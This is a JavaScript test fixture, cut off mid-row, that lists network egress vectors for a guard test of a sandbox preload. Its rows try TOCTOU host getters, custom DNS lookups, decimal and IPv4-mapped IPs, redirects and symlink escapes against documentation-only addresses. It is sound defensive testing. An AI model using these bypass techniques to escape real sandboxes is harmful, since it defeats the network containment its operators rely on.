// Guard support (kun test): TABELLEN over alle utgående vektorer preloaden skal stoppe (og noen loopback-former den skal slippe gjennom).
// Delt av probe-skriptet (egress-matrix-probe.mjs, kjører radene under den ekte preloaden i en ekte ManagedProcess) og vakten
// (test/guard/egress-matrix.guard.test.ts, som leser forventningene). Mål er kun RFC 5737-adresser (192.0.2.1 med unike porter) og `.invalid`-navn:
// i en privat nettverks-navnerom med lokkeduer (se runbooken) treffer en vektor som IKKE er stoppet en lokkedue, og det er beviset på at raden er ekte.
//   kind "blocked"   = må avvises med ESYSEGRESS OG gi minst én loggført `egress_blocked`-hendelse som matcher `expect`.
//   kind "connected" = må lykkes, og ingen `egress_blocked`.
//   kind "passes"    = må IKKE avvises av preloaden (klassifisering; selve forbindelsen kan feile, f.eks. uten IPv6), og ingen `egress_blocked`.
//   kind "rewritten" = lytting uten vert: må ende på 127.0.0.1 og gi `listen_rewritten`.
import { execFile, execFileSync, exec, execSync, fork, spawn, spawnSync } from "node:child_process";
import dgram from "node:dgram";
import dns, { lookup as namedLookup, resolve4 as namedResolve4 } from "node:dns";
import { lookup as namedPromisesLookup } from "node:dns/promises";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync } from "node:fs";
import http from "node:http";
import http2 from "node:http2";
import https from "node:https";
import inspector, { open as namedInspectorOpen } from "node:inspector";
import inspectorPromises from "node:inspector/promises";
import { createRequire } from "node:module";
import net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import tls from "node:tls";
import { Worker } from "node:worker_threads";

export const DECOY = "192.0.2.1";

const connectOutcome = (socket) =>
  new Promise((resolve, reject) => {
    socket.once("connect", () => {
      socket.destroy();
      resolve("connected");
    });
    socket.once("error", reject);
  });

/**
 * Som `connectOutcome`, men krever først at `socket.connecting` er sann rett etter at `connect()` er kalt (som i et ekte kall, også når preloaden
 * avviser det): http2 og undici ser på flagget for å avgjøre om de skal vente på `connect`. Et manglende flagg gir en annen feil enn preloadens,
 * så raden regnes ikke som «blokkert».
 */
const connectingOutcome = (socket) => {
  if (socket.connecting !== true) {
    socket.destroy();
    return Promise.reject(Object.assign(new Error("connecting_flag_not_set"), { code: "ROW_CONNECTING_UNSET" }));
  }
  return connectOutcome(socket);
};

const httpOutcome = (mod, options) =>
  new Promise((resolve, reject) => {
    const req = mod.request(options, (res) => {
      res.resume();
      resolve("responded");
    });
    req.once("error", reject);
    req.end();
  });

const wsOutcome = (ws) =>
  new Promise((resolve, reject) => {
    if (typeof ws.addEventListener === "function") {
      ws.addEventListener("open", () => resolve("open"));
      ws.addEventListener("error", (e) => reject((e && e.error) || Object.assign(new Error("ws_error"), { code: "WS_ERROR" })));
    } else {
      ws.on("open", () => resolve("open"));
      ws.on("error", reject);
    }
  });

const callbackOutcome = (call) => new Promise((resolve, reject) => call((error) => (error ? reject(error) : resolve("resolved"))));

const dgramSend = (socket, ...args) =>
  new Promise((resolve, reject) =>
    socket.send(Buffer.from("x"), ...args, (error) => {
      socket.close();
      if (error) reject(error);
      else resolve("sent");
    })
  );

/** Som `dgramSend`, men på en socket som allerede er bundet (sendingen går da rett til `doSend`, uten et andre kall til `send`). */
const boundDgramSend = (...args) =>
  new Promise((resolve, reject) => {
    const socket = dgram.createSocket("udp4");
    socket.once("error", reject);
    socket.bind(0, () => resolve(dgramSend(socket, ...args)));
  });

const listenOutcome = (server, ...args) =>
  new Promise((resolve, reject) => {
    server.once("error", reject);
    server.listen(...args, () => {
      const address = server.address();
      server.close();
      resolve(`listening:${address && typeof address === "object" ? address.address : String(address)}`);
    });
  });

const workerOutcome = (file, options) =>
  new Promise((resolve, reject) => {
    const worker = new Worker(file, options);
    worker.once("message", (message) => {
      void worker.terminate();
      if (message.result === "connected") resolve("connected");
      else reject(Object.assign(new Error(`worker_error:${message.code}`), { code: message.code }));
    });
    worker.once("error", reject);
  });

const bindingThrows = (name) => () => process.binding(name);

/** `dgram.Socket#bind(...args)`: lykkes med `listening:<adressen den ble bundet til>`, avvises med bind-feilen (preloadens ESYSEGRESS kommer som en feilhendelse). */
const bindOutcome = (...args) =>
  new Promise((resolve, reject) => {
    const socket = dgram.createSocket("udp4");
    socket.once("error", (error) => {
      socket.close();
      reject(error);
    });
    socket.once("listening", () => {
      const address = socket.address();
      socket.close();
      resolve(`listening:${address.address}`);
    });
    socket.bind(...args);
  });
const loopbackOnly = (result) => (result === "listening:127.0.0.1" ? result : Promise.reject(new Error(result)));

/**
 * Et alternativobjekt der et felt svarer ulikt etter HVEM som leser: preloaden (kallstakken går gjennom sys-preload/classify) får `forPreload`, alle andre
 * (node selv, senere) får `forOthers`. Slik er raden uavhengig av hvor mange ganger node leser feltet FØR preloaden: en preload som dømmer originalobjektet og
 * lar node lese det på nytt (TOCTOU) ville koblet til `forOthers`, mens en som sender sitt øyeblikksbilde videre gjør det ikke. Det er den UMIDDELBARE
 * kalleren som avgjør (stakklinje 3: 0 = «Error», 1 = denne funksjonen, 2 = getteren), ikke hele stakken: node leser feltet fra en `realListen`/`realConnect`
 * som preloaden selv kalte, så hele stakken inneholder alltid preloaden, også når det er node som leser.
 */
const seenBy = (forPreload, forOthers) => {
  // Første ikke-innebygde kallerramme (en `String(x)`/`x + ""` har en `<anonymous>`-ramme mellom `toString` og den som ba om teksten).
  const caller = (new Error().stack ?? "").split("\n").slice(3).find((line) => !line.includes("<anonymous>")) ?? "";
  return /sys-preload|classify\.mjs/.test(caller) ? forPreload : forOthers;
};
const flipping = (forPreload, forOthers, extra) => ({ ...extra, get host() { return seenBy(forPreload, forOthers); } });
const flippingAddress = (forPreload, forOthers, extra) => ({ ...extra, get address() { return seenBy(forPreload, forOthers); } });

// Hver funksjon på de fire dns-flatene UNNTATT en eksplisitt liste over det som ikke slår opp noe. En funksjon en nyere node legger til havner i
// feiende kall, og feiler vakten til noen har vurdert den (enten blokkert i preloaden eller satt på listen med begrunnelse).
const DNS_NOT_QUERIES = new Set(["constructor", "Resolver", "promises", "lookup", "lookupService", "getServers", "setServers", "setLocalAddress", "cancel", "setDefaultResultOrder", "getDefaultResultOrder"]);
const rejectedByPreload = (error) => Boolean(error && (error.code === "ESYSEGRESS" || /sys_egress_blocked/.test(String(error.message))));
async function dnsSweep() {
  const surfaces = [
    ["dns", dns, false],
    ["dns.promises", dns.promises, true],
    ["dns.Resolver", new dns.Resolver(), false],
    ["dns.promises.Resolver", new dns.promises.Resolver(), true]
  ];
  const out = [];
  for (const [label, target, promises] of surfaces) {
    const names = new Set();
    for (let object = target; object && object !== Object.prototype; object = Object.getPrototypeOf(object)) for (const name of Object.getOwnPropertyNames(object)) names.add(name);
    for (const fn of [...names].sort()) {
      if (typeof target[fn] !== "function" || DNS_NOT_QUERIES.has(fn)) continue;
      const host = fn === "reverse" ? "192.0.2.14" : `sweep-${label.replace(/\W/g, "")}-${fn}.matrix.invalid`.toLowerCase();
      let blocked = false;
      try {
        if (promises) await target[fn](host);
        else await new Promise((resolve, reject) => target[fn](host, (error, result) => (error ? reject(error) : resolve(result))));
      } catch (error) {
        blocked = rejectedByPreload(error);
      }
      out.push({ fn: `${label}.${fn}`, blocked });
    }
  }
  return JSON.stringify(out);
}

/** Opprettes av proben FØR radene kjøres: loopback-tjener, unix-tjenere inne i/utenfor harnessens rot, symlenke ut av roten. */
export async function setupContext({ voicePkg, systemPkg, unixRoot, workerFile }) {
  const ctx = { voicePkg, systemPkg, unixRoot, workerFile, servers: [] };
  const httpServer = http.createServer((_req, res) => res.end("ok"));
  await new Promise((resolve) => httpServer.listen(0, "127.0.0.1", resolve));
  ctx.port = httpServer.address().port;
  ctx.servers.push(httpServer);
  const redirector = http.createServer((_req, res) => {
    res.writeHead(302, { location: `http://${DECOY}:7018/` });
    res.end();
  });
  await new Promise((resolve) => redirector.listen(0, "127.0.0.1", resolve));
  ctx.redirectPort = redirector.address().port;
  ctx.servers.push(redirector);
  const outside = mkdtempSync(join(tmpdir(), "sys-matrix-outside-"));
  const inside = join(unixRoot, "matrix-inside");
  mkdirSync(inside, { recursive: true });
  ctx.outsideSock = join(outside, "s.sock");
  ctx.insideSock = join(inside, "s.sock");
  ctx.escapeLink = join(inside, "escape.sock");
  for (const path of [ctx.outsideSock, ctx.insideSock]) {
    const server = http.createServer((_req, res) => res.end("ok"));
    await new Promise((resolve) => server.listen(path, resolve));
    ctx.servers.push(server);
  }
  symlinkSync(ctx.outsideSock, ctx.escapeLink);
  // En SØSKENMAPPE med samme tekstlige prefiks som roten (`<rot>-sibling`): ligger utenfor roten, men `startsWith(rot)` uten skilletegn ville sluppet den inn.
  ctx.siblingDir = `${unixRoot}-sibling`;
  mkdirSync(ctx.siblingDir, { recursive: true });
  ctx.siblingSock = join(ctx.siblingDir, "s.sock");
  const sibling = http.createServer((_req, res) => res.end("ok"));
  await new Promise((resolve) => sibling.listen(ctx.siblingSock, resolve));
  ctx.servers.push(sibling);
  return ctx;
}

export function closeContext(ctx) {
  for (const server of ctx.servers) server.close();
  // Søskenmappen ligger utenfor harnessens tmp-rot og må ryddes her (vakten rydder kun roten).
  if (ctx.siblingDir !== undefined) rmSync(ctx.siblingDir, { recursive: true, force: true });
}

const nameOf = (n) => `v-${n}.matrix.invalid`;

/** Radene. `expect` = delmengde av feltene i den loggførte hendelsen (sammenlignet som strenger). */
export const VECTORS = [
  // ---- TCP / tls / http / http2 / websocket --------------------------------------------------------------------------------------
  { id: "T01", name: "fetch_global_ip", kind: "blocked", expect: { via: "fetch", host: DECOY, port: "7001" }, run: async () => (await fetch(`http://${DECOY}:7001/`)).status },
  { id: "T02", name: "http_request", kind: "blocked", expect: { via: "net", host: DECOY, port: "7002" }, run: () => httpOutcome(http, { host: DECOY, port: 7002, path: "/" }) },
  { id: "T03", name: "https_request", kind: "blocked", expect: { via: "net", host: DECOY, port: "7003" }, run: () => httpOutcome(https, { host: DECOY, port: 7003, path: "/", rejectUnauthorized: false }) },
  { id: "T04", name: "net_connect_options", kind: "blocked", expect: { via: "net", host: DECOY, port: "7004" }, run: () => connectOutcome(net.connect({ host: DECOY, port: 7004 })) },
  { id: "T05", name: "net_connect_positional", kind: "blocked", expect: { via: "net", host: DECOY, port: "7005" }, run: () => connectOutcome(net.connect(7005, DECOY)) },
  { id: "T06", name: "net_socket_connect", kind: "blocked", expect: { via: "net", host: DECOY, port: "7006" }, run: () => connectOutcome(new net.Socket().connect(7006, DECOY)) },
  {
    id: "T07", name: "net_connect_localhost_custom_lookup", kind: "blocked", expect: { via: "net", host: "localhost", port: "7007", note: "custom_lookup" },
    run: () => connectOutcome(net.connect({ host: "localhost", port: 7007, lookup: (_h, o, cb) => (o && o.all ? cb(null, [{ address: DECOY, family: 4 }]) : cb(null, DECOY, 4)) }))
  },
  {
    id: "T08", name: "http_request_localhost_custom_lookup", kind: "blocked", expect: { via: "net", host: "localhost", port: "7008", note: "custom_lookup" },
    run: () => httpOutcome(http, { host: "localhost", port: 7008, path: "/", lookup: (_h, o, cb) => (o && o.all ? cb(null, [{ address: DECOY, family: 4 }]) : cb(null, DECOY, 4)) })
  },
  { id: "T09", name: "tls_connect", kind: "blocked", expect: { via: "net", host: DECOY, port: "7009" }, run: () => connectOutcome(tls.connect({ host: DECOY, port: 7009, rejectUnauthorized: false })) },
  {
    id: "T10", name: "http2_connect", kind: "blocked", expect: { via: "net", host: DECOY, port: "7010" },
    // node pakker en socket uten OS-håndtak inn i en JSStreamSocket og melder `connect` på sesjonen like før feilen kommer: «tilkoblet» regnes først
    // som sant når sesjonen har holdt seg åpen i et sekund uten feil.
    run: () =>
      new Promise((resolve, reject) => {
        const session = http2.connect(`http://${DECOY}:7010`);
        let timer;
        session.once("connect", () => {
          timer = setTimeout(() => {
            session.destroy();
            resolve("connected");
          }, 1_000);
        });
        session.once("error", (error) => {
          clearTimeout(timer);
          reject(error);
        });
        session.once("close", () => {
          clearTimeout(timer);
          resolve("closed");
        });
      })
  },
  // undici kaster årsaken til en mislykket WebSocket-håndhilsen og gir bare «Received network error or non-101 status code»: feilen kan ikke
  // kjennes igjen (opaque), men den loggførte hendelsen kan, og at forbindelsen aldri lykkes.
  { id: "T11", name: "websocket_global", kind: "blocked", opaque: true, expect: { via: "net", host: DECOY, port: "7017" }, run: () => wsOutcome(new globalThis.WebSocket(`ws://${DECOY}:7017/`)) },
  {
    id: "T12", name: "fetch_redirect_from_loopback", kind: "blocked", expect: { via: "net", host: DECOY, port: "7018" },
    run: async (ctx) => (await fetch(`http://127.0.0.1:${ctx.redirectPort}/`)).status
  },
  { id: "T13", name: "net_connect_ipv4_mapped", kind: "blocked", expect: { via: "net", host: `::ffff:${DECOY}`, port: "7019" }, run: () => connectOutcome(net.connect({ host: `::ffff:${DECOY}`, port: 7019 })) },
  // 3221225985 = 192.0.2.1 som ett desimaltall: getaddrinfo godtar det, så uten sperre ville forbindelsen gått til lokkeduen.
  { id: "T14", name: "net_connect_decimal_ip", kind: "blocked", expect: { via: "net", host: "3221225985", port: "7020" }, run: () => connectOutcome(net.connect({ host: "3221225985", port: 7020 })) },
  { id: "T15", name: "net_connect_127_prefix_name", kind: "blocked", expect: { via: "net", host: "127.0.0.1.matrix.invalid", port: "7021" }, run: () => connectOutcome(net.connect({ host: "127.0.0.1.matrix.invalid", port: 7021 })) },
  { id: "T16", name: "net_connect_hostname", kind: "blocked", expect: { via: "net", host: "net-rogue.invalid", port: "80" }, run: () => connectOutcome(net.connect({ host: "net-rogue.invalid", port: 80 })) },
  {
    id: "T17", name: "ws_package_client", kind: "blocked", expect: { via: "net", host: "ws-rogue.invalid" },
    run: (ctx) => {
      const WS = createRequire(ctx.voicePkg)("ws");
      return wsOutcome(new WS("wss://ws-rogue.invalid/socket"));
    }
  },
  {
    id: "T18", name: "pg_foreign_host", kind: "blocked", expect: { via: "net", host: DECOY, port: "7022" },
    run: async (ctx) => {
      const { Client } = createRequire(ctx.systemPkg)("pg");
      const client = new Client({ host: DECOY, port: 7022, user: "u", password: "p", database: "d", connectionTimeoutMillis: 3000 });
      client.on("error", () => undefined);
      await client.connect();
      return "connected";
    }
  },
  { id: "T19", name: "fetch_unknown_host", kind: "blocked", expect: { via: "fetch", host: "example.invalid" }, run: async () => (await fetch("https://example.invalid/path?x=1")).status },
  { id: "T20", name: "fetch_known_unfaked_vendor", kind: "blocked", expect: { via: "fetch", host: "discord.com", method: "POST" }, run: async () => (await fetch("https://discord.com/api/v10/users/@me", { method: "POST" })).status },
  // En leverandørtabell slått opp via prototypekjeden ville ruttet disse til FakeWorld i stedet for å blokkere dem.
  { id: "T21", name: "fetch_host_constructor", kind: "blocked", expect: { via: "fetch", host: "constructor" }, run: async () => (await fetch("https://constructor/x")).status },
  { id: "T22", name: "fetch_host___proto__", kind: "blocked", expect: { via: "fetch", host: "__proto__" }, run: async () => (await fetch("https://__proto__/x")).status },
  {
    // Tokens i en blokkert sti må aldri havne i loggen: bot-token og lange segmenter redigeres. Tokenet settes sammen i kjøretid.
    id: "T23", name: "fetch_path_redaction", kind: "blocked", expect: { via: "fetch", host: "redact.matrix.invalid", path: "/bot<redacted>/<redacted>/getMe" },
    run: async () => (await fetch(`https://redact.matrix.invalid/${["bot", "1234567890", ":", "Q".repeat(35)].join("")}/${"z".repeat(30)}/getMe?k=${"y".repeat(20)}`)).status
  },
  // En verts-getter (eller `toString`) som svarer ulikt hver gang den leses: preloaden dømmer ETT øyeblikksbilde og sender nøyaktig det videre til node.
  // Loopback først -> tilkoblingen går til loopback-tjeneren (ingen ytre adresse nås); lokkeduen først -> blokkert.
  { id: "T25", name: "net_connect_host_getter_loopback_then_decoy", kind: "connected", run: (ctx) => connectOutcome(net.connect(flipping("127.0.0.1", DECOY, { port: ctx.port }))) },
  { id: "T26", name: "net_connect_host_getter_decoy_then_loopback", kind: "blocked", expect: { via: "net", host: DECOY, port: "7026" }, run: () => connectOutcome(net.connect(flipping(DECOY, "127.0.0.1", { port: 7026 }))) },
  { id: "T27", name: "socket_connect_host_getter_loopback_then_decoy", kind: "connected", run: (ctx) => connectOutcome(new net.Socket().connect(flipping("localhost", DECOY, { port: ctx.port }))) },
  {
    id: "T28", name: "net_connect_host_tostring_loopback_then_decoy", kind: "connected",
    run: (ctx) => connectOutcome(net.connect({ port: ctx.port, host: { toString: () => seenBy("127.0.0.1", DECOY) } }))
  },
  { id: "T24", name: "net_connect_marks_connecting", kind: "blocked", expect: { via: "net", host: DECOY, port: "7023" }, run: () => connectingOutcome(net.connect({ host: DECOY, port: 7023 })) },
  // ---- unix-sokler: kun under harnessens rot ---------------------------------------------------------------------------------------
  { id: "U01", name: "unix_socket_outside_root", kind: "blocked", expect: { via: "unix" }, run: (ctx) => connectOutcome(net.connect({ path: ctx.outsideSock })) },
  { id: "U02", name: "http_socketPath_outside_root", kind: "blocked", expect: { via: "unix" }, run: (ctx) => httpOutcome(http, { socketPath: ctx.outsideSock, path: "/" }) },
  { id: "U03", name: "unix_symlink_out_of_root", kind: "blocked", expect: { via: "unix" }, run: (ctx) => connectOutcome(net.connect({ path: ctx.escapeLink })) },
  { id: "U04", name: "unix_abstract_namespace", kind: "blocked", expect: { via: "unix", host: "\u0000sys-matrix-abstract" }, run: () => connectOutcome(net.connect({ path: "\u0000sys-matrix-abstract" })) },
  { id: "U05", name: "unix_socket_inside_root", kind: "connected", run: (ctx) => connectOutcome(net.connect({ path: ctx.insideSock })) },
  { id: "U06", name: "http_socketPath_inside_root", kind: "connected", run: (ctx) => httpOutcome(http, { socketPath: ctx.insideSock, path: "/" }) },
  { id: "U07", name: "unix_connect_marks_connecting", kind: "blocked", expect: { via: "unix" }, run: (ctx) => connectingOutcome(net.connect({ path: ctx.outsideSock })) },
  // `Socket#connect` kalt DIREKTE med en streng (net.connect pakker argumentene om til et objekt først): et stinavn er en unix-sokkel, et tall i en streng er en port.
  { id: "U08", name: "unix_socket_connect_string_outside_root", kind: "blocked", expect: { via: "unix" }, run: (ctx) => connectOutcome(new net.Socket().connect(ctx.outsideSock)) },
  { id: "U09", name: "unix_socket_connect_string_inside_root", kind: "connected", run: (ctx) => connectOutcome(new net.Socket().connect(ctx.insideSock)) },
  { id: "U10", name: "net_socket_connect_string_port", kind: "blocked", expect: { via: "net", host: DECOY, port: "7024" }, run: () => connectOutcome(new net.Socket().connect("7024", DECOY)) },
  // En søskenmappe med samme tekstlige prefiks som roten ligger UTENFOR roten (`<rot>-sibling`).
  { id: "U11", name: "unix_socket_sibling_dir_same_prefix", kind: "blocked", expect: { via: "unix" }, run: (ctx) => connectOutcome(net.connect({ path: ctx.siblingSock })) },
  // ---- lytting: tom/uspesifisert vert blir 127.0.0.1 ------------------------------------------------------------------------------
  { id: "L01", name: "listen_port_only", kind: "rewritten", expect: { via: "listen", host: "(unspecified)", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0) },
  { id: "L02", name: "listen_ipv4_unspecified", kind: "rewritten", expect: { via: "listen", host: "0.0.0.0", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "0.0.0.0") },
  { id: "L03", name: "listen_ipv6_unspecified", kind: "rewritten", expect: { via: "listen", host: "::", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "::") },
  { id: "L04", name: "listen_options_object", kind: "rewritten", expect: { via: "listen", host: "(unspecified)", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), { port: 0 }) },
  { id: "L05", name: "listen_empty_host", kind: "rewritten", expect: { via: "listen", host: "(unspecified)", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "") },
  // Kølengden (backlog) skal følge med omskrivingen: hendelsen viser den som kom fram («undefined» = ingen kølengde ble sendt videre).
  { id: "L06", name: "listen_backlog_form", kind: "rewritten", expect: { via: "listen", host: "0.0.0.0", to: "127.0.0.1", backlog: "123" }, run: () => listenOutcome(http.createServer(), 0, "0.0.0.0", 123) },
  { id: "L07", name: "listen_callback_only", kind: "rewritten", expect: { via: "listen", host: "(unspecified)", to: "127.0.0.1" }, run: () => listenOutcome(net.createServer()) },
  { id: "L08", name: "listen_explicit_non_loopback", kind: "blocked", expect: { via: "listen", host: "192.0.2.77" }, run: () => listenOutcome(http.createServer(), 0, "192.0.2.77") },
  { id: "L09", name: "listen_explicit_loopback", kind: "connected", run: () => listenOutcome(http.createServer(), 0, "127.0.0.1").then((r) => (r === "listening:127.0.0.1" ? r : Promise.reject(new Error(r)))) },
  { id: "L10", name: "listen_localhost_name", kind: "passes", run: () => listenOutcome(http.createServer(), 0, "localhost") },
  // Unix-sokler er ikke et nettverksgrensesnitt: lyttingen slippes urørt gjennom, og vakten krever at ingen `listen_rewritten` ble skrevet for den.
  { id: "L11", name: "listen_options_path", kind: "passes", run: (ctx) => listenOutcome(net.createServer(), { path: `${ctx.insideSock}.l11` }) },
  { id: "L12", name: "listen_path_string", kind: "passes", run: (ctx) => listenOutcome(net.createServer(), `${ctx.insideSock}.l12`) },
  // (port, backlog): et tall som andre argument er kølengden, ikke en vert. En kølengde som ikke er et endelig tall (NaN) sendes ikke videre.
  { id: "L13", name: "listen_port_backlog_form", kind: "rewritten", expect: { via: "listen", host: "(unspecified)", to: "127.0.0.1", backlog: "77" }, run: () => listenOutcome(http.createServer(), 0, 77) },
  { id: "L14", name: "listen_backlog_not_a_finite_number", kind: "rewritten", expect: { via: "listen", host: "0.0.0.0", to: "127.0.0.1", backlog: "undefined" }, run: () => listenOutcome(http.createServer(), 0, "0.0.0.0", Number.NaN) },
  // Alle skrivemåter av «alle grensesnitt»: også de IPv6-formene sandkassen ikke kan binde (de skrives om til IPv4-loopback FØR noe bindes, så raden kjører her).
  { id: "L15", name: "listen_ipv4_mapped_unspecified", kind: "rewritten", expect: { via: "listen", host: "::ffff:0.0.0.0", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "::ffff:0.0.0.0") },
  { id: "L16", name: "listen_ipv4_mapped_unspecified_hex", kind: "rewritten", expect: { via: "listen", host: "::ffff:0:0", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "::ffff:0:0") },
  { id: "L17", name: "listen_ipv6_double_colon_zero", kind: "rewritten", expect: { via: "listen", host: "::0", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "::0") },
  { id: "L18", name: "listen_ipv6_expanded_zero", kind: "rewritten", expect: { via: "listen", host: "0:0:0:0:0:0:0:0", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), 0, "0:0:0:0:0:0:0:0") },
  { id: "L19", name: "listen_ipv6_bracketed_unspecified", kind: "rewritten", expect: { via: "listen", host: "[::]", to: "127.0.0.1" }, run: () => listenOutcome(http.createServer(), { port: 0, host: "[::]" }) },
  // Verten i et alternativobjekt leses ÉN gang: loopback først og «alle grensesnitt» andre gang binder til loopback (aldri 0.0.0.0).
  { id: "L20", name: "listen_options_host_getter_loopback_then_any", kind: "connected", run: () => listenOutcome(http.createServer(), flipping("127.0.0.1", "0.0.0.0", { port: 0 })).then(loopbackOnly) },
  // ---- udp --------------------------------------------------------------------------------------------------------------------
  { id: "D01", name: "dgram_send_direct", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7140" }, run: () => dgramSend(dgram.createSocket("udp4"), 7140, DECOY) },
  {
    id: "D02", name: "dgram_connect_then_send", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7141" },
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        socket.once("error", reject);
        socket.connect(7141, DECOY, (error) => {
          if (error) return reject(error);
          socket.send(Buffer.from("x"), (sendError) => {
            socket.close();
            return sendError ? reject(sendError) : resolve("sent");
          });
        });
      })
  },
  {
    id: "D03", name: "dgram_localhost_custom_lookup", kind: "blocked", expect: { via: "dgram", host: DECOY, note: "resolved_from_name" },
    run: () => dgramSend(dgram.createSocket({ type: "udp4", lookup: (_h, _family, cb) => cb(null, DECOY, 4) }), 7142, "localhost")
  },
  { id: "D04", name: "dgram_send_string_port", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7143" }, run: () => dgramSend(dgram.createSocket("udp4"), "7143", DECOY) },
  { id: "D05", name: "dgram_send_offset_length_form", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7144" }, run: () => dgramSend(dgram.createSocket("udp4"), 0, 1, 7144, DECOY) },
  { id: "D06", name: "dgram_send_hostname", kind: "blocked", expect: { via: "dgram", host: "udp-rogue.matrix.invalid", port: "7145" }, run: () => dgramSend(dgram.createSocket("udp4"), 7145, "udp-rogue.matrix.invalid") },
  {
    id: "D07", name: "dgram_connect_callback_error", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7146" },
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        socket.once("error", reject);
        socket.connect(7146, DECOY, (error) => {
          socket.close();
          return error ? reject(error) : resolve("connected");
        });
      })
  },
  { id: "D08", name: "dgram_send_loopback_string_port", kind: "connected", run: () => dgramSend(dgram.createSocket("udp4"), "9", "127.0.0.1") },
  { id: "D09", name: "dgram_send_localhost_name", kind: "passes", run: () => dgramSend(dgram.createSocket("udp4"), 9, "localhost") },
  // En UBUNDET socket binder seg først og kaller så send på nytt med normaliserte argumenter (to posisjonelle), så D01 og D05 dekker den lange formen
  // bare via det andre kallet. En BUNDET socket tar alle former rett til sending: adressen må leses riktig i selve første kall.
  { id: "D10", name: "dgram_send_bound_socket_direct", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7147" }, run: () => boundDgramSend(7147, DECOY) },
  { id: "D11", name: "dgram_send_bound_socket_offset_length_form", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7148" }, run: () => boundDgramSend(0, 1, 7148, DECOY) },
  // En lukket socket har ingen handle å vokte navneoppslaget gjennom: sending til et NAVN (selv «localhost») kan ikke garanteres loopback og avvises.
  {
    id: "D12", name: "dgram_closed_socket_send_name", kind: "blocked", expect: { via: "dgram", host: "localhost", note: "lookup_not_guardable" },
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        socket.close(() => {
          try {
            socket.send(Buffer.from("x"), 7149, "localhost", (error) => (error ? reject(error) : resolve("sent")));
          } catch (error) {
            reject(error);
          }
        });
      })
  },
  // Avvisningen må leveres på den veien kalleren faktisk lyttet på: kun callback (ingen feillytter) og kun feillytter (ingen callback).
  {
    id: "D13", name: "dgram_connect_callback_without_error_listener", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7150" },
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        socket.connect(7150, DECOY, (error) => {
          socket.close();
          return error ? reject(error) : resolve("connected");
        });
      })
  },
  {
    id: "D14", name: "dgram_connect_error_listener_without_callback", kind: "blocked", expect: { via: "dgram", host: DECOY, port: "7151" },
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        socket.once("error", (error) => {
          socket.close();
          reject(error);
        });
        socket.connect(7151, DECOY);
      })
  },
  { id: "D15", name: "dgram_send_default_loopback", kind: "connected", run: () => dgramSend(dgram.createSocket("udp4"), 9) },
  // Navneoppslagsvakten settes på én gang per socket (en ny innpakning per sending ville vokst for hver pakke): oppslagsfunksjonen er den samme etter andre sending.
  {
    id: "D16", name: "dgram_name_lookup_guard_installed_once", kind: "connected",
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        const lookupOf = () => socket[Object.getOwnPropertySymbols(socket).find((s) => s.description === "state symbol")].handle.lookup;
        const fail = (error) => {
          socket.close();
          reject(error);
        };
        socket.once("error", fail);
        socket.bind(0, () => {
          socket.send(Buffer.from("x"), 9, "localhost", (first) => {
            if (first) return fail(first);
            const installed = lookupOf();
            return socket.send(Buffer.from("x"), 9, "localhost", (second) => {
              if (second) return fail(second);
              const same = lookupOf() === installed;
              socket.close();
              return same ? resolve("installed_once") : reject(new Error("lookup_wrapped_again"));
            });
          });
        });
      })
  },
  // bind er en lytting: manglende/uspesifisert adresse blir loopback (som net.Server#listen), en ytre adresse blokkeres. En usbundet send/connect binder selv.
  { id: "D17", name: "dgram_bind_port_only", kind: "rewritten", expect: { via: "dgram", host: "(unspecified)", to: "127.0.0.1" }, run: () => bindOutcome(0) },
  { id: "D18", name: "dgram_bind_ipv4_unspecified", kind: "rewritten", expect: { via: "dgram", host: "0.0.0.0", to: "127.0.0.1" }, run: () => bindOutcome(0, "0.0.0.0") },
  { id: "D19", name: "dgram_bind_options_object", kind: "rewritten", expect: { via: "dgram", host: "(unspecified)", to: "127.0.0.1" }, run: () => bindOutcome({ port: 0 }) },
  { id: "D20", name: "dgram_bind_no_arguments", kind: "rewritten", expect: { via: "dgram", host: "(unspecified)", to: "127.0.0.1" }, run: () => bindOutcome() },
  { id: "D21", name: "dgram_bind_external_address", kind: "blocked", expect: { via: "dgram", host: DECOY, note: "bind" }, run: () => bindOutcome(0, DECOY) },
  { id: "D22", name: "dgram_bind_options_external_address", kind: "blocked", expect: { via: "dgram", host: DECOY, note: "bind" }, run: () => bindOutcome({ port: 0, address: DECOY }) },
  { id: "D23", name: "dgram_bind_hostname", kind: "blocked", expect: { via: "dgram", host: "udp-bind.matrix.invalid", note: "bind" }, run: () => bindOutcome(0, "udp-bind.matrix.invalid") },
  { id: "D24", name: "dgram_bind_explicit_loopback", kind: "connected", run: () => bindOutcome(0, "127.0.0.1").then(loopbackOnly) },
  { id: "D25", name: "dgram_bind_options_address_getter_loopback_then_any", kind: "connected", run: () => bindOutcome(flippingAddress("127.0.0.1", "0.0.0.0", { port: 0 })).then(loopbackOnly) },
  {
    id: "D26", name: "dgram_implicit_bind_by_send_is_loopback", kind: "connected",
    run: () =>
      new Promise((resolve, reject) => {
        const socket = dgram.createSocket("udp4");
        socket.once("error", reject);
        socket.send(Buffer.from("x"), 9, "127.0.0.1", (error) => {
